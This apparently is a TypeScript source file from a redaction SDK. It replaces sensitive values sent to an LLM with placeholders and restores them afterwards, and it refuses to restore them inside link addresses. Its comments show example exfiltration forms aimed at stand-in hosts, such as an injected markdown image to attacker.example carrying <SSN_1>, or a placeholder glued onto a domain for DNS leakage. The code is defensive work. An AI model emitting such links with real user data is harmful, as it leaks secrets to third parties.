// Consistent placeholders for the LLM, and restore on the way back.
//
// Every sensitive value sent to the LLM is replaced by a typed, numbered,
// stable placeholder:
//
//   "234-12-1234"          -> <SSN_1>
//   "AKIAIOSFODNN7EXAMPLE" -> <AWS_KEY_1>
//   "bob@example.com"      -> <EMAIL_1>
//
// Within one map the same value always gets the same placeholder, so the
// model can still tell values apart. The model answers with placeholders and
// they are swapped back for the caller. The map lives in memory only.
//
// Port of taintward/sdk/placeholders.py (without the vault backend).

import { createHmac, randomBytes } from "node:crypto";
import type { Sensitivity } from "./detect/index.js";

/** <PERSON_1>, < PERSON_1 >, <person_1>, &lt;PERSON_1&gt; (HTML-escaped). */
export const PLACEHOLDER_SOURCE = String.raw`(?:<|&lt;)\s*([A-Za-z][A-Za-z0-9_]*?)_(\d{1,6})\s*(?:>|&gt;)`;
const PLACEHOLDER_G = new RegExp(PLACEHOLDER_SOURCE, "g");
const PLACEHOLDER_FULL = new RegExp(`^${PLACEHOLDER_SOURCE}$`);
const EXACT_FULL = new RegExp(`^${PLACEHOLDER_SOURCE}$`);
const PLACEHOLDER_ANY = new RegExp(PLACEHOLDER_SOURCE);

// Tolerant restore: forms real models write instead of <PERSON_1> (measured
// for the Python SDK, see docs/placeholders-eval.md):
//
//   bracketed  [PERSON_1] {PERSON_1} {{PERSON_1}} (PERSON_1) <Person 1>
//              <PERSON-1> \<PERSON\_1\> «PERSON_1» ＜PERSON_1＞ 【PERSON_1】
//   bare       PERSON_1, Person_1, PERSON\_1 (markdown escaped)
//
// A form is restored only when it names a placeholder that is in this map,
// so text like "[Step 1]" is never touched. The Python SDK also restores
// "Person 1" when that is unambiguous; this port does not.
const WORD = String.raw`[^\P{L}][\p{L}\p{N}]*`;
const SEP = String.raw`(?:\\?[_＿]|[ \-])`;
const OPEN = String.raw`\\?(?:<|&lt;|\{\{|\[\[|\[|\{|\(|«|‹|〈|《|＜|【|「|『)`;
const CLOSE = String.raw`\\?(?:>|&gt;|\}\}|\]\]|\]|\}|\)|»|›|〉|》|＞|】|」|』)`;
const TOLERANT_SOURCE =
  String.raw`(?<exact>(?:<|&lt;)\s*(?<elabel>[A-Za-z][A-Za-z0-9_]*?)_(?<enum>\d{1,6})\s*(?:>|&gt;))` +
  String.raw`|(?<open>${OPEN})[ \t]*(?<blabel>${WORD}(?:${SEP}${WORD})*?)${SEP}?(?<bnum>\d{1,6})[ \t]*${CLOSE}` +
  String.raw`|(?<![\p{L}\p{N}_\\])(?<ulabel>${WORD}(?:\\?[_＿]${WORD})*?)\\?[_＿](?<unum>\d{1,6})(?![\p{L}\p{N}_])`;
const TOLERANT_G = new RegExp(TOLERANT_SOURCE, "gu");
const TOLERANT_ANY = new RegExp(TOLERANT_SOURCE, "u");
/** A bare form glued to a word before or after it ("EXAMPLEPERSON_1", "PERSON_1ghp_..."), see reserve(). */
const GLUED_G = /(\p{L}[\p{L}_]{0,39})\\?[_＿](\d{1,6})/gu;
const GLUED_ANY = new RegExp(GLUED_G.source, "u");
/** <PERSON> with no number: the model dropped the number (never restored). */
const NUMBERLESS_G = /(?:<|&lt;|\[)\s*([A-Za-z][A-Za-z_]*)\s*(?:>|&gt;|\])/g;

/** Other names models use for a label, mostly from translating it. */
const ALIASES: Record<string, string> = {
  NAME: "PERSON", PERSONA: "PERSON", PERSONNE: "PERSON", PERSONE: "PERSON",
  PERSOON: "PERSON", NOMBRE: "PERSON", NOM: "PERSON",
  MAIL: "EMAIL", E_MAIL: "EMAIL", CORREO: "EMAIL", COURRIEL: "EMAIL",
  TELEFONO: "PHONE", TELEFON: "PHONE", TELEPHONE: "PHONE", TEL: "PHONE",
  SOZIALVERSICHERUNGSNUMMER: "SSN",
  TARJETA: "CARD", CARTE: "CARD", KARTE: "CARD", CREDIT_CARD: "CARD",
  名前: "PERSON", 氏名: "PERSON", 姓名: "PERSON", 名字: "PERSON", 人物: "PERSON",
  メールアドレス: "EMAIL", メール: "EMAIL", 电子邮件: "EMAIL", 邮箱: "EMAIL",
  電話番号: "PHONE", 电话: "PHONE", 电话号码: "PHONE",
};

/** Detector entity type -> short placeholder label. */
const LABELS: Record<string, string> = {
  PERSON: "PERSON",
  US_SSN: "SSN",
  USA_SSN: "SSN",
  EMAIL_ADDRESS: "EMAIL",
  PHONE_NUMBER: "PHONE",
  AWS_ACCESS_KEY: "AWS_KEY",
  GITHUB_TOKEN: "GITHUB_TOKEN",
  GENERIC_API_KEY: "API_KEY",
  CREDIT_CARD: "CARD",
  IBAN_CODE: "IBAN",
  IP_ADDRESS: "IP",
  US_BANK_NUMBER: "BANK_ACCOUNT",
  US_DRIVER_LICENSE: "DRIVER_LICENSE",
  US_PASSPORT: "PASSPORT",
  LOCATION: "LOCATION",
  DATE_TIME: "DATE",
  URL: "URL",
  ORGANIZATION: "ORG",
  IN_AADHAAR: "AADHAAR",
  IN_PAN: "PAN",
  OVERSIZE_VALUE: "TOO_LARGE",
  UNSCANNED_VALUE: "UNSCANNED",
};

// Labels that look like Taintward placeholders even when this map does not
// have them: an unknown <PHONE_1> is worth a warning, an unknown [Step 1] is not.
const VOCAB: ReadonlySet<string> = new Set([...Object.values(LABELS), ...Object.keys(ALIASES), "SECRET", "PII"]);

/** What a model answer holds besides exact placeholders (forms, never values). */
export interface RestoreReport {
  /** Rewritten forms that were still restored, e.g. [PERSON_1]. */
  repaired: string[];
  /** Forms that point at a known placeholder but are not safe to restore. */
  lost: string[];
  /** Placeholders that are not in the map, e.g. an invented <PERSON_3>. */
  unknown: string[];
  /** Known placeholders inside a link or image address, left as they are (gap G1). */
  blocked: string[];
}

type Kind = "exact" | "repaired" | "lost" | "unknown" | "blocked" | "ignore";

/** 'Aws key', 'AWS\\_KEY', full-width 'ＰＥＲＳＯＮ' -> 'AWS_KEY' / 'PERSON'. */
function normLabel(raw: string): string {
  return raw.normalize("NFKC").toUpperCase().replace(/[\s\-\\_]+/g, "_").replace(/^_+|_+$/g, "");
}

function isTitle(raw: string): boolean {
  return /^\p{Lu}[\p{Ll}\p{N}]*(?:[ _]\p{Lu}[\p{Ll}\p{N}]*)*$/u.test(raw);
}

// Known values shorter than this are not force-redacted by findKnown: a two
// letter value would match inside too many unrelated words.
const MIN_KNOWN_LEN = 3;

// Link and image addresses (gap G1 in docs/threat-model.md). The same rules as
// the Python SDK. A placeholder is inside one when
// * the word it is part of starts a URL: a scheme, "www.", or a host written
//   as "//host", "\\\\host" or "/\\host". Browsers also take "https:host" and
//   read "\\" as "/". A JSON text inside the text may write "/" as "\\/" or
//   "\\u002f",
// * the word before it holds a bare host and a path or query
//   ("attacker.example/<SSN_1>"): chat apps turn such text into a link and
//   often fetch it for a preview,
// * it is in an address in angle brackets ("<https://host/a b>"), a markdown
//   link target or an HTML URL attribute that is still open. Those may hold
//   spaces and may start on the next line; a blank line ends them,
// * it is in the address of a markdown reference definition ("[1]: /a?b"),
// * it is glued to a host name after it ("<SSN_1>.attacker.example",
//   "<SSN_1>-x.evil.com", "<SSN_1>@evil.com"): a DNS lookup of that name
//   would send the value to the owner of the domain. That needs two more
//   parts: "<PERSON_1>.pdf" and "Hello <PERSON_1>.Thanks" are ordinary text.
// The rules are for the text as the model wrote it and for the text with the
// real values in it, see inLinks().
// Every pattern reads the text once: none may go back over it per match.
const URL_START = new RegExp(
  String.raw`[a-z0-9+.\-]://` +
    String.raw`|(?<![a-z0-9+.\-])(?:(?:https?|wss?|ftp):(?=[^\s])|file:[/\\]{2})` +
    String.raw`|(?<![\p{L}\p{N}_])www\.|(?<![a-z])(?:mailto|data):` +
    String.raw`|\\u00(?:2f|3a)` +
    String.raw`|(?:(?<![^ \t\n\xa0])|[=<("'\[])[/\\]{2,}(?=[^\s/\\"'])`,
  "giu",
);
const BARE_HOST = new RegExp( // as its group 1: the end of the host is enough
  String.raw`(?<![\p{L}\p{N}_.%+\-])[\p{L}\p{N}_.%+\-]+@[\p{L}\p{N}_.\-]+` + // a mail address, which is no host
    String.raw`|((?:[\p{L}\p{N}]\.(?:xn--[a-z0-9\-]+|\p{L}{2,63})|(?<![\p{L}\p{N}])(?<![\p{L}\p{N}]\.)(?:\d{1,3}\.){3}\d{1,3})` +
    String.raw`\.?(?::\d{1,5})?\\*[/?#])`,
  "giu",
);
const REF_DEF = /(?<![^\n])[ \t]{0,3}\[[^\]\n]{1,999}\]:[ \t]+[^\s]/gu; // Markdown has the same limit
const ANGLE = new RegExp( // up to its ">", over a <SSN_1> in it
  String.raw`(<[ \t]*(?:[a-z][a-z0-9+.\-]*://|(?:https?|wss?|ftp):|file:[/\\]{2}|www\.|[/\\]{2,}))` +
    String.raw`[^<>\n\\]*(?:(?:\\[^\n]|<[^<>\n]*>)[^<>\n\\]*)*`,
  "giu",
);
const MD_TARGET = /(\]\()[^)]*/g;
const URL_ATTR_NAME = String.raw`(?<![\p{L}\p{N}_])(?:href|src|srcset|action|formaction|poster|background|cite|ping|data|style)`;
const URL_ATTR = new RegExp(String.raw`${URL_ATTR_NAME}\s*=\s*(["']?)`, "giu");
const URL_ATTR_AT_END = new RegExp(String.raw`${URL_ATTR_NAME}\s*=?\s*$`, "iu");
// "< " and then "https://host/a b>", "[1]: " and then "/a?b".
const ADDRESS_NEXT = /<[ \t]*$|(?<![^\n])(?:[ \t]{0,3}\[[^\]\n]{0,999}(?:\]:?[ \t]*)?|[ \t]{1,3})$/u;
// "<https://host/a <b" and then ">c": ANGLE goes on.
const ANGLE_REST = /(?:<[^<>\n]*|\\)?$/uy;
// A placeholder in a tag does not end it: its value takes the place of the "<" and ">".
const IN_TAG = String.raw`<\s*[a-z][\p{L}\p{N}_ \-\\]*\p{Nd}\s*\\?>`;
// An HTML tag up to its ">"; one in quotes does not end it.
const TAG = new RegExp(String.raw`<[a-z][^<>"']*(?:(?:"[^"]*(?:"|$)|'[^']*(?:'|$)|${IN_TAG})[^<>"']*)*`, "giu");
const UNQUOTED = new RegExp(String.raw`[^\s<>]*(?:(?:${IN_TAG}|<)[^\s<>]*)*`, "iuy"); // an attribute's value
const WORD_END = /[ \t\n]/g;
const BLANK_LINE = /\n[ \t]*\n/g;
// What follows a placeholder that is part of a host name, or of a mail address.
const HOST_AFTER = /^[\p{L}\p{N}_\-]*\.[\p{L}\p{N}_\-]+\.[\p{L}\p{N}_\-]/u;
const MAIL_AFTER = /^[\p{L}\p{N}_.%+\-]*@[\p{L}\p{N}_]/u;
// A tail that may still become one of them (a stream holds it back).
const AFTER_PARTIAL = /^[\p{L}\p{N}_.%+\-]*@?$/u;
// Longest host name: no more text than this after a placeholder matters.
const HOST_MAX = 256;
// Characters around a value that decide whether findKnown finds it.
const AROUND = 64;

/** Index of the first number in the sorted `list` that is over `x`. */
function firstOver(list: readonly number[], x: number): number {
  let lo = 0;
  let hi = list.length;
  while (lo < hi) {
    const mid = (lo + hi) >> 1;
    if (list[mid]! > x) hi = mid;
    else lo = mid + 1;
  }
  return lo;
}

/**
 * The addresses in one paragraph: where each starts, in order, and how far
 * the ones up to it reach.
 */
function linkSpans(text: string): { starts: number[]; reach: number[] } {
  const endOf = (pattern: RegExp, pos: number): number => {
    pattern.lastIndex = pos;
    return pattern.exec(text)?.index ?? text.length;
  };
  const endsOf = (pattern: RegExp, group = 0): number[] =>
    [...text.matchAll(pattern)].flatMap((m) => (m[group] ? [m.index! + m[0].length] : []));

  const spans: Array<[number, number]> = [];
  const urls = endsOf(URL_START);
  for (const found of [urls, endsOf(BARE_HOST, 1), endsOf(REF_DEF)]) {
    let end = -1;
    for (const start of found) {
      if (start <= end) continue; // in the same word as the one before
      end = endOf(WORD_END, start);
      spans.push([start, end]);
    }
  }
  for (const pattern of [ANGLE, MD_TARGET]) {
    for (const m of text.matchAll(pattern)) spans.push([m.index! + m[1]!.length, m.index! + m[0].length]);
  }
  const tags = [...text.matchAll(TAG)];
  let t = 0;
  let unquotedEnd = -1;
  for (const m of text.matchAll(URL_ATTR)) {
    const at = m.index!;
    while (t < tags.length && tags[t]!.index! + tags[t]![0].length <= at) t++;
    const inTag = t < tags.length && tags[t]!.index! < at;
    let start = at + m[0].length;
    let end: number;
    if (m[1]) {
      end = text.indexOf(m[1], start);
      if (end < 0) end = text.length;
      // data="..." in code: only a value with a URL in it
      if (!inTag) start = urls[firstOver(urls, start - 1)] ?? text.length + 1;
    } else if (inTag && start > unquotedEnd) {
      UNQUOTED.lastIndex = start;
      end = unquotedEnd = start + UNQUOTED.exec(text)![0].length;
    } else {
      continue;
    }
    if (start <= end) spans.push([start, end]);
  }
  spans.sort((a, b) => a[0] - b[0]);
  let far = -1;
  return { starts: spans.map((s) => s[0]), reach: spans.map((s) => (far = Math.max(far, s[1]))) };
}

/**
 * May an address or a tag that starts in `text` (which ends with a line break
 * or a space) go on after it?
 */
function openAtEnd(text: string): boolean {
  for (const pattern of [MD_TARGET, TAG]) {
    for (const m of text.matchAll(pattern)) if (m.index! + m[0].length === text.length) return true;
  }
  for (const m of text.matchAll(ANGLE)) {
    ANGLE_REST.lastIndex = m.index! + m[0].length;
    if (ANGLE_REST.test(text)) return true;
  }
  for (const m of text.matchAll(URL_ATTR)) if (m[1] && !text.includes(m[1], m.index! + m[0].length)) return true;
  const lastWord = Math.max(0, text.trimEnd().length - 20);
  return (
    URL_ATTR_AT_END.test(text.slice(lastWord)) || ADDRESS_NEXT.test(text.slice(text.lastIndexOf("\n", lastWord) + 1))
  );
}

/**
 * `text` without the start that no link of the text after it is in. At least
 * AROUND characters stay, for a look at what is next to a value.
 */
function stillNeeded(text: string): string {
  const end = text.length - AROUND;
  if (end <= 0) return text;
  let start = 0;
  for (const m of text.slice(0, end).matchAll(BLANK_LINE)) start = m.index! + m[0].length;
  const line = text.lastIndexOf("\n", end - 1) + 1;
  if (line > start && !openAtEnd(text.slice(start, line))) start = line;
  const word = text.lastIndexOf(" ", end - 1);
  // a dot: this is not the start of a line
  return word > start && !openAtEnd(text.slice(start, word + 1)) ? "." + text.slice(word) : text.slice(start);
}

/**
 * Which parts of a text are inside a link or image address (gap G1). Reads
 * only the paragraphs it is asked about, each of them once.
 */
class Links {
  private readonly starts = [0];
  private readonly ends: number[] = [];
  private readonly spans = new Map<number, ReturnType<typeof linkSpans>>();

  constructor(private readonly text: string) {
    for (const m of text.matchAll(BLANK_LINE)) {
      this.ends.push(m.index!);
      this.starts.push(m.index! + m[0].length);
    }
    this.ends.push(text.length);
  }

  /** See inUrl. `mail`: also as a part of a mail address. */
  inside(pos: number, end?: number, mail = true): boolean {
    if (end !== undefined) {
      const after = this.text.slice(end, end + HOST_MAX);
      if (HOST_AFTER.test(after) || (mail && MAIL_AFTER.test(after))) return true;
    }
    const n = firstOver(this.starts, pos) - 1;
    const base = this.starts[n]!;
    let spans = this.spans.get(n);
    if (!spans) this.spans.set(n, (spans = linkSpans(this.text.slice(base, this.ends[n]))));
    const i = firstOver(spans.starts, pos - base) - 1;
    return i >= 0 && spans.reach[i]! >= pos - base;
  }
}

/**
 * Is position `pos` of `text` inside a link or image address? `end` is where
 * the placeholder that starts at `pos` ends: the text after it is checked too
 * (part of a host name).
 */
export function inUrl(text: string, pos: number, end?: number): boolean {
  return new Links(text).inside(pos, end);
}

/** A placeholder in a text and its real value. */
type Value = [start: number, end: number, value: string];

/**
 * Which of the placeholders are in a link or image address (gap G1)? The
 * positions where they start.
 *
 * A real value can be a part of the address, too: "<IP_1>/?d=<SSN_1>",
 * "<SSN_1>.<PERSON_1>.com". So this looks at the text as the model wrote it,
 * and then at the text with the values that are not in a link in it, until no
 * more are found. `before`: the text before `text` (a stream). `shown`: the
 * same with its values (see asPart).
 */
function inLinks(text: string, values: readonly Value[], before = "", shown = before): Set<number> {
  let links = new Links(before + text);
  const inside = values.filter(([start, end]) => links.inside(before.length + start, before.length + end));
  const found = new Set(inside.map((v) => v[0]));
  for (let round = 0; round < 5; round++) {
    if (found.size === values.length) return found;
    let out = shown;
    let at = 0;
    const places: Array<[start: number, pos: number, end: number]> = [];
    for (const [start, end, value] of values) {
      if (found.has(start)) continue;
      out += text.slice(at, start);
      places.push([start, out.length, out.length + value.length]);
      out += asPart(value);
      at = end;
    }
    links = new Links(out + text.slice(at));
    // Not the mail address: "<PERSON_1>-<EMAIL_1>" holds no host of anyone else.
    const more = places.filter(([, pos, end]) => links.inside(pos, end, false));
    if (more.length === 0) return found;
    for (const [start] of more) found.add(start);
  }
  return new Set(values.map((v) => v[0]));
}

/**
 * `value` for a look at the links around it. A space in it must not end a
 * link: when the value is in one, it is not put in, and the link goes on.
 */
const asPart = (value: string): string => value.replace(/\s/g, "\xa0");

/** Where the JSON string holding position `pos` starts (after its quote); 0 if none. */
function jsonStringStart(s: string, pos: number): number {
  let i = pos > 0 ? s.lastIndexOf('"', pos - 1) : -1;
  while (i >= 0) {
    let j = i;
    while (j > 0 && s[j - 1] === "\\") j--;
    if ((i - j) % 2 === 0) return i + 1; // not an escaped quote
    i = i > 0 ? s.lastIndexOf('"', i - 1) : -1;
  }
  return 0;
}

/** The next quote from `pos` that starts or ends a JSON string, or -1. */
function nextQuote(s: string, pos: number): number {
  for (let i = s.indexOf('"', pos); i >= 0; i = s.indexOf('"', i + 1)) {
    let j = i;
    while (j > pos && s[j - 1] === "\\") j--;
    if ((i - j) % 2 === 0) return i;
  }
  return -1;
}

// "\\u003c" for "<" in JSON is common: Gemini and Ollama write it, and .NET
// with a capital C.
const JSON_ESCAPE = /\\(?:u([0-9a-fA-F]{4})|([^u]))/g;
const JSON_CHARS: Record<string, string> = { b: "\b", f: "\f", n: "\n", r: "\r", t: "\t" };

/**
 * A part of a JSON string: `raw` as it is written, `text` what it says.
 * Placeholders and links are looked for in `text`.
 */
class JsonText {
  readonly text: string;
  /** Length of an escape at the end that is not complete yet. */
  readonly cutEscape: number = 0;
  // Where both texts line up, after each escape.
  private readonly textAt = [0];
  private readonly rawAt = [0];

  constructor(readonly raw: string) {
    if (!raw.includes("\\")) {
      this.text = raw;
      return;
    }
    let out = "";
    let at = 0;
    for (const m of raw.matchAll(JSON_ESCAPE)) {
      out += raw.slice(at, m.index) + (m[1] ? String.fromCharCode(parseInt(m[1], 16)) : (JSON_CHARS[m[2]!] ?? m[2]!));
      at = m.index! + m[0].length;
      this.textAt.push(out.length);
      this.rawAt.push(at);
    }
    this.text = out + raw.slice(at);
    const rest = raw.indexOf("\\", at);
    if (rest >= 0 && raw.length - rest < 6) this.cutEscape = raw.length - rest;
  }

  /** The position in `raw` of position `pos` in `text`. */
  toRaw(pos: number): number {
    const i = firstOver(this.textAt, pos) - 1;
    return this.rawAt[i]! + pos - this.textAt[i]!;
  }
}

/**
 * A JSON document cut at the quotes that start and end its strings: where
 * each part starts, the part, and whether it is a key.
 */
function* jsonParts(text: string): Generator<{ at: number; part: JsonText; key: boolean }> {
  let at = 0;
  let inside = false;
  for (let end; (end = nextQuote(text, at)) >= 0; at = end + 1, inside = !inside) {
    KEY_END.lastIndex = end;
    yield { at, part: new JsonText(text.slice(at, end)), key: inside && KEY_END.test(text) };
  }
  yield { at, part: new JsonText(text.slice(at)), key: false };
}

const KEY_END = /"\s*:/y;
// A JSON document in a string of another one ({"body": "{\"to\": ...}"}) is
// restored as one, up to this many levels.
const JSON_LEVELS = 4;

/** `value` as it is written inside a JSON string (without the quotes). */
const jsonInner = (value: string): string => JSON.stringify(value).slice(1, -1);

// JSON inside of other text: in a code block, one document per line, after some
// words. Objects and lists in code are written like it, { name: "x", ok: true },
// and their strings have the same escapes.
const JSON_TOKEN = /[ \t\r\n]*(?:([{}[\]:,"])|([\p{L}\p{N}_.+\-$]{1,64}))?/uy;
const JSON_STRING_END = /["\\\x00-\x1f]/g; // eslint-disable-line no-control-regex

/**
 * Reads a text piece by piece and says whether it has just stopped in a string
 * of a JSON document. Any "{" or "[" can start one; it is over at the first
 * thing that JSON does not have there.
 */
class JsonScan {
  /** The brackets that are still open. */
  private closing: string[] = [];
  /** What fits next in a document: "K" a key or "}", "V" a value or "]", "v" a value, a colon, or a comma or closing bracket. */
  private next: "K" | "V" | "v" | ":" | "," = "V";
  /** Reads what the open string says. */
  private string?: JsonScan;

  /** `fresh`: the text that is not read yet. */
  constructor(
    private fresh = "",
    private readonly level = 0,
  ) {}

  add(text: string): void {
    this.fresh += text;
  }

  /** How many strings the text ends in: 0 after `Hello`, 1 after `{"a": "b`, 2 after `{"a": "{\"b\": \"c`. */
  depth(): number {
    if (this.level > JSON_LEVELS) return 0;
    const text = this.fresh;
    this.fresh = text.slice(this.read(text));
    return this.string ? 1 + this.string.depth() : 0;
  }

  /** Reads `text` up to a word or an escape that may go on, and returns where that is. */
  private read(text: string): number {
    let at = 0;
    while (at < text.length) {
      if (this.string) {
        const end = stringEnd(text, at);
        const part = new JsonText(text.slice(at, end));
        const cut = end === text.length ? part.cutEscape : 0;
        this.string.add(part.text.slice(0, part.text.length - cut));
        if (end === text.length || text.slice(end) === "\\") return end - cut;
        at = end;
        this.string = undefined;
        if (text[end] === '"') {
          at++;
          this.next = this.next === "K" ? ":" : ",";
        } else {
          this.closing = []; // a line break: no string of JSON holds one
        }
      } else if (this.closing.length === 0) {
        const starts = [text.indexOf("{", at), text.indexOf("[", at)].filter((i) => i >= 0);
        if (starts.length === 0) return text.length;
        at = Math.min(...starts);
        this.open(text[at++]!);
      } else {
        JSON_TOKEN.lastIndex = at;
        const [all, mark = "", word = ""] = JSON_TOKEN.exec(text)!;
        at += all.length;
        if (at === text.length && !mark) return at - word.length;
        this.token(mark, word !== "");
      }
    }
    return at;
  }

  private open(bracket: string): void {
    this.closing.push(bracket === "{" ? "}" : "]");
    this.next = bracket === "{" ? "K" : "V";
  }

  private token(mark: string, word: boolean): void {
    const { next } = this;
    const last = this.closing[this.closing.length - 1];
    if ((word || mark === '"') && (next === "K" || next === "V" || next === "v")) {
      if (mark) this.string = new JsonScan("", this.level + 1);
      else this.next = next === "K" ? ":" : ",";
    } else if (mark === "{" || mark === "[") {
      if (next !== "V" && next !== "v") this.closing = []; // maybe the start of another document
      this.open(mark);
    } else if (mark === ":" && next === ":") {
      this.next = "v";
    } else if (mark === "," && next === ",") {
      this.next = last === "}" ? "K" : "V";
    } else if (mark === last && (next === "," || next === (mark === "}" ? "K" : "V"))) {
      this.closing.pop();
      this.next = ",";
    } else {
      this.closing = [];
    }
  }
}

/**
 * Where the JSON string that is open at `at` ends: at its quote, at a character
 * that no string holds, at a backslash that is the last character, or at the
 * end of the text.
 */
function stringEnd(text: string, at: number): number {
  JSON_STRING_END.lastIndex = at;
  for (let m; (m = JSON_STRING_END.exec(text)); ) {
    if (m[0] !== "\\" || !(text.charCodeAt(m.index + 1) >= 0x20)) return m.index;
    JSON_STRING_END.lastIndex = m.index + 2;
  }
  return text.length;
}

/**
 * `values` with the escapes that they need in JSON inside of `text`. `scan`
 * has read the text before it, and reads it, too.
 */
function inJson(text: string, values: readonly Value[], scan: JsonScan): Value[] {
  let at = 0;
  const out = values.map(([start, end, value]): Value => {
    scan.add(text.slice(at, start));
    at = start;
    if (jsonInner(value) !== value) for (let n = scan.depth(); n > 0; n--) value = jsonInner(value);
    return [start, end, value];
  });
  scan.add(text.slice(at));
  return out;
}

/** A change in a text: where it starts and ends, and the new text there. undefined: no change. */
type Edit = [start: number, end: number, text: string | undefined];

/** Where a placeholder stood in a text that was restored: the start and end of the value, and what the model wrote there. */
export type Place = [start: number, end: number, wrote: string];

function applyEdits(text: string, edits: Iterable<Edit>): string {
  let out = "";
  let at = 0;
  for (const [start, end, value] of edits) {
    if (value === undefined) continue;
    out += text.slice(at, start) + value;
    at = end;
  }
  return out + text.slice(at);
}

function restoreInUrlsDefault(): boolean {
  const env = (globalThis as { process?: { env?: Record<string, string | undefined> } }).process?.env;
  return ["1", "true", "yes", "on"].includes((env?.TAINTWARD_RESTORE_IN_URLS ?? "").trim().toLowerCase());
}

export interface PlaceholderMapOptions {
  /**
   * Also restore placeholders inside link and image addresses. Default false
   * (or TAINTWARD_RESTORE_IN_URLS=1): an injected
   * ![x](https://attacker.example/?d=<SSN_1>) keeps the placeholder (gap G1).
   */
  restoreInUrls?: boolean;
}

/** Placeholder label for a detector entity type, e.g. US_SSN -> SSN. */
export function labelFor(entityType: string | undefined, sensitivity: Sensitivity): string {
  if (entityType && LABELS[entityType]) return LABELS[entityType]!;
  if (entityType) {
    const safe = entityType.toUpperCase().replace(/[^A-Z0-9]+/g, "_").replace(/^_+|_+$/g, "");
    if (safe) return safe;
  }
  return sensitivity === "secret" ? "SECRET" : "PII";
}

/** A detection-shaped span for a value the map already knows. */
export interface KnownSpan {
  entityType: string;
  start: number;
  end: number;
  score: number;
  sensitivity: Sensitivity;
  /** How often the text was decoded to find the value (see detect/escapes.ts). */
  level?: number | undefined;
}

interface Entry {
  value: string;
  entityType: string;
  sensitivity: Sensitivity;
}

/** What redaction needs of a map: a PlaceholderMap, or one that looks for fewer values (KnownValues). */
export interface Placeholders {
  readonly size: number;
  reserve(value: unknown): void;
  placeholderFor(value: string, entityType?: string, sensitivity?: Sensitivity): string;
  findKnown(text: string): KnownSpan[];
}

/** Is there an ASCII letter or digit at `i`? */
function isWordAt(text: string, i: number): boolean {
  const c = text.charCodeAt(i);
  return (c >= 48 && c <= 57) || (c >= 65 && c <= 90) || (c >= 97 && c <= 122);
}

const areDigits = (text: string, i: number): boolean => /^\d\d$/.test(text.slice(i, i + 2));

/**
 * With a space, a dash, an "@"... in it, a value is not a part of a word by
 * chance: findKnown also finds it with letters right next to it.
 */
const isLong = (value: string): boolean => value.length >= 6 && /[^\p{L}\p{N}]/u.test(value);

/**
 * The value is at this place of `text`: is it the value, and not a part of
 * another word or number? A model writes "<PERSON_1>s Auto" in German, or
 * "SSN<SSN_1>", and gets that back with the real value in it.
 */
function standsAt(text: string, start: number, end: number, { value, entityType }: Entry): boolean {
  const before = start > 0 && isWordAt(text, start - 1);
  if (!before && !isWordAt(text, end)) return true;
  if (isLong(value)) return !(start > 0 && areDigits(text, start - 1)) && !areDigits(text, end - 1);
  return entityType === "PERSON" && /^\p{Lu}/u.test(value) && !before && text[end] === "s" && !isWordAt(text, end + 1);
}

function canonical(label: string, num: string): string {
  return `<${label.toUpperCase()}_${parseInt(num, 10)}>`;
}

const KEY = randomBytes(32);

/** The key is random, so nobody can find a short value again from its hash. */
const hashOf = (value: string, before = ""): string =>
  createHmac("sha256", KEY).update(before).update(value, "utf16le").digest("base64url").slice(0, 22);

/**
 * @internal
 * Which value has which placeholder at one point of a conversation. The values
 * are not in it, only a hash of each. With it, a later request gives each value
 * the same name again, and none of these names to another value, see
 * PlaceholderMap.goOnFrom.
 */
export class Names {
  constructor(
    /** Hash of a value -> name. Only the first `size` of them: maps that go on from these add to it. */
    readonly of: Map<string, string>,
    /** A hash of the first 1, 2, 3... of them. */
    readonly starts: string[],
    readonly size: number,
    readonly counts: ReadonlyMap<string, number>,
    readonly first: number,
    /** Names that no value can have. */
    readonly reserved: ReadonlySet<string>,
    /** About how many bytes it adds to the ones before it. */
    readonly weight: number,
  ) {}

  /** Do these start with all of the other ones? */
  goesOnFrom({ size, starts }: Names): boolean {
    return size <= this.size && (size === 0 || this.starts[size - 1] === starts[size - 1]);
  }
}

/** What a map knows of earlier requests. */
const noPast = () => ({
  first: 0, // numbers start behind this one, see startAfter()
  // See names(). Another map can have added more behind the first `size` ones.
  names: new Map<string, string>(),
  starts: [] as string[],
  size: 0,
  named: 0, // so many placeholders of this map are in them
  weighed: 0,
  older: new Map<string, string>(), // name -> hash of its value, see goOnFrom()
  nobody: new Set<string>(), // names that had two meanings
});

/** Placeholder <-> real value map for one run (one conversation). */
export class PlaceholderMap implements Placeholders {
  private byValue = new Map<string, string>();
  private byPlaceholder = new Map<string, Entry>();
  private counts = new Map<string, number>();
  // Placeholder names that were already in the input text: never given to a
  // value, so restore leaves them as they are. See reserve().
  private reserved = new Set<string>();
  // The first characters of the known values -> the lengths of the values that
  // start with them, longest first. See findKnown().
  private known = new Map<string, number[]>();
  private firsts = new Set<string>(); // the characters that long values start with
  private labels = new Set<string>(); // PERSON, SSN, ... of the placeholders so far
  private readonly past = noPast(); // one object, because withSetting() shares it
  readonly restoreInUrls: boolean;

  constructor(options: PlaceholderMapOptions = {}) {
    this.restoreInUrls = options.restoreInUrls ?? restoreInUrlsDefault();
  }

  /** The stable placeholder for `value`; a new one if it is unseen. */
  placeholderFor(value: string, entityType?: string, sensitivity: Sensitivity = "pii"): string {
    const have = this.byValue.get(value) ?? this.earlierName(value);
    const entry = { value, entityType: entityType ?? "", sensitivity };
    if (have !== undefined) {
      if (!this.byPlaceholder.has(have)) this.enter(have, entry);
      return have;
    }
    const label = labelFor(entityType, sensitivity);
    let n = (this.counts.get(label) ?? this.past.first) + 1;
    let ph = `<${label}_${n}>`;
    while (this.byPlaceholder.has(ph) || this.reserved.has(ph)) {
      n += 1;
      ph = `<${label}_${n}>`;
    }
    this.counts.set(label, n);
    this.enter(ph, entry);
    return ph;
  }

  /** The placeholder that `value` had in an earlier request. */
  private earlierName(value: string): string | undefined {
    const { older, names } = this.past;
    if (!older.size) return undefined;
    const hash = hashOf(value);
    const name = names.get(hash);
    return name !== undefined && older.get(name) === hash ? name : undefined;
  }

  private enter(ph: string, entry: Entry): void {
    const { value } = entry;
    this.byPlaceholder.set(ph, entry);
    this.byValue.set(value, ph);
    this.labels.add(ph.slice(1, ph.lastIndexOf("_")));
    if (value.length < MIN_KNOWN_LEN) return;
    const start = value.slice(0, MIN_KNOWN_LEN);
    const lengths = this.known.get(start) ?? [];
    if (!lengths.includes(value.length)) this.known.set(start, [...lengths, value.length].sort((a, b) => b - a));
    if (isLong(value)) this.firsts.add(value[0]!);
  }

  /**
   * @internal
   * Number new values from `number` + 1, or higher. For a conversation with
   * earlier placeholders that this map does not know.
   */
